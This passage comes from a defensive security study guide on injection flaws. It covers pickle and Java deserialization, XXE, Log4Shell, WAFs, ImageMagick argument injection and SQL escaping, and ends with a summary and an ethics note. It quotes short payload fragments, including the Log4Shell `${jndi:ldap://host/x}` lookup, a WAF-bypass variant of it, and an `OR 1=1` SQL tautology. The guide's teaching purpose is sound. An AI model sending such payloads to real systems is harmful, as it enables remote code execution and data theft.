Unpickling runs a program in pickle's VM, which can import any callable (`GLOBAL`) and call it with chosen args (`REDUCE`) — arbitrary code execution. An HMAC stops attackers forging blobs *only while the key is secret*. Leaked keys (repos, error pages, SSRF to env) have repeatedly become RCE (Django's old PickleSerializer sessions). Defense in depth: use a data-only format (JSON) *and* a MAC, so key secrecy isn't the only thing between you and RCE.

**10. Explain a Java deserialization gadget chain to a non-Java engineer.**
`readObject` reconstructs objects of any serializable class on the classpath and runs their deserialization hooks. The attacker can't send new code but chooses which existing classes to instantiate and how to wire their fields, so one hook calls a method on a field (`HashMap`→`hashCode`), which calls another (`LazyMap.get`→a `Transformer`), ending in reflection to `Runtime.exec`. It's ROP for objects: reusing existing "gadget" fragments in an attacker-chosen order. Fixes: don't deserialize untrusted data; JEP 290 allowlist filters; data-only formats.

**11. Is Python's `xml.etree` vulnerable to XXE?**
No, not to external entity file reads. ElementTree (expat) doesn't fetch external entities and reports an undefined entity instead. Since 3.7.1, SAX defaults external general entities off; expat ≥ 2.4.1 has billion-laughs protection. The real Python risks are lxml with `resolve_entities=True` (or lxml < 5 defaults), and XML handled by non-Python components. `defusedxml` is the belt-and-braces choice. In Java, the JAXP factories historically *were* vulnerable by default — the main modern XXE source.

**12. What can an attacker do with XXE besides reading files?**
SSRF (entity URLs at internal services or cloud metadata), blind out-of-band exfiltration via parameter entities + attacker DTD, error-based exfiltration through file-not-found messages, DoS via entity expansion (billion laughs) or reading `/dev/random`, and in some stacks (PHP `expect://`) command execution. On Java, `jar:` URLs drop temp files and old `netdoc:`/`gopher:` enabled protocol smuggling.

**13. How was Log4Shell an injection vulnerability?**
Log4j 2 treated logged *messages* as templates and evaluated `${...}` lookups, including `${jndi:ldap://host/x}`, which made the JVM do a JNDI lookup and (on older JDKs) load a remote class. Any attacker-controlled string that got logged became code for the logger — classic data-to-code confusion inside a "passive" sink. Fixes: upgrade to 2.17.1+. Mitigations: egress filtering (blocked the LDAP callback), WAF rules (bypassed by `${${lower:j}ndi:...}`), SBOMs to find affected versions.

**14. Where would you put a WAF in your injection defense strategy?**
As a detection and time-buying layer: virtual patching while a fix rolls out, blocking commodity scanners, alerts. Not the control. WAFs match syntax, and injection payloads have unlimited equivalent encodings (comments, case, alternative functions, JSON vs form bodies), and WAFs can't see second-order flows or internal traffic. The real control is channel separation in code, backed by SAST, least privilege and egress control.

**15. Your app runs `convert user_upload.png out.jpg` with an argv list. What can still go wrong?**
The filename can start with `-` (option injection) — use `--` or `./`. The *content* can exploit ImageMagick: ImageTragick (CVE-2016-3714) used delegate commands in MVG/SVG; format detection follows content, not extension; Ghostscript-backed formats (PS/PDF/EPS) have had many RCEs. Mitigate: restrict formats via `policy.xml`, validate magic bytes, sandbox (no network, seccomp, separate container), prefer a narrower library (libvips).

**16. A developer escapes SQL with `value.replace("'", "''")`. Is that safe?**
Doubling quotes is correct for standard string literals in some engines but fragile. It fails in MySQL with `NO_BACKSLASH_ESCAPES` off (a trailing `\` escapes the closing quote), with multibyte charset tricks, in numeric contexts with no quotes (`WHERE id = 1 OR 1=1`), for identifiers, and in `LIKE` patterns — and must be applied at every call site forever. Use parameters.

---

## 9. If you remember nothing else

1. **Injection is code/data confusion.** One string carried both code and data, and the interpreter guessed wrong.
2. **The fix is separate channels:** parameterized queries, argv lists + `shell=False`, render context, data-only formats, DTD-free parsing. Everything else is weaker.
3. **The fix hierarchy:** separate channels > allowlist validation > context-exact escaping > (WAF/blocklist, which is not a fix).
4. **You can't parameterize structure** (table/column names, `ORDER BY`) — allowlist it.
5. **Second-order counts:** every query uses parameters for every value, whatever its origin (including your own DB).
6. **"No shell" isn't enough:** argument injection (`-f`, `--upload-pack`) still bites — validate, use `--`, prefer libraries.
7. **SSTI, pickle, XXE and unsafe YAML are code execution,** not "just parsing". Pass data as data; never build template source, unpickle, or enable DTDs on untrusted input.
8. **Signing a dangerous format isn't a fix** — a leaked key is RCE again. Use a safe format *and* a MAC.
9. **Know your defaults:** modern Python XML is safe unless you turn resolution on; Java JAXP was unsafe by default. lxml flipped at version 5.
10. **Pin every fix with a regression test** that sends the payload and asserts safe behaviour — exactly what each lab's `test.sh` does.

---

**Further reading** (from the README): OWASP Cheat Sheets (SQLi Prevention, Query Parameterization, OS Command Injection Defense, Deserialization, XXE Prevention); SQLite C API (`sqlite3_prepare_v2`, `sqlite3_bind_*`) and PostgreSQL "Extended Query" protocol docs; Python docs (`pickle` warning, the "XML vulnerabilities" table, `subprocess` security); James Kettle, "Server-Side Template Injection" (Black Hat 2015); Frohoff & Lawrence, "Marshalling Pickles" (AppSecCali 2015) and the `ysoserial` project; Muñoz & Mirosh, "Friday the 13th: JSON Attacks" (Black Hat 2017); Timothy Morgan, "XML Schema, DTD, and Entity Attacks"; JEP 290; the Log4Shell (CVE-2021-44228) advisory; PortSwigger Web Security Academy labs; CWE-89, -78, -88, -1336, -502, -611, -117.

> **Ethics:** practice injection only on these labs, intentionally-vulnerable apps (DVWA, Juice Shop, WebGoat), CTFs, or systems you're authorized to test. Payloads can destroy data (stacked queries, `DROP`, shell commands) and expose real people's data. On an authorized engagement use read-only proofs (`SELECT @@version`, `id`), stop at proof of impact, and report. Unauthorized testing is a crime (CFAA, Computer Misuse Act).
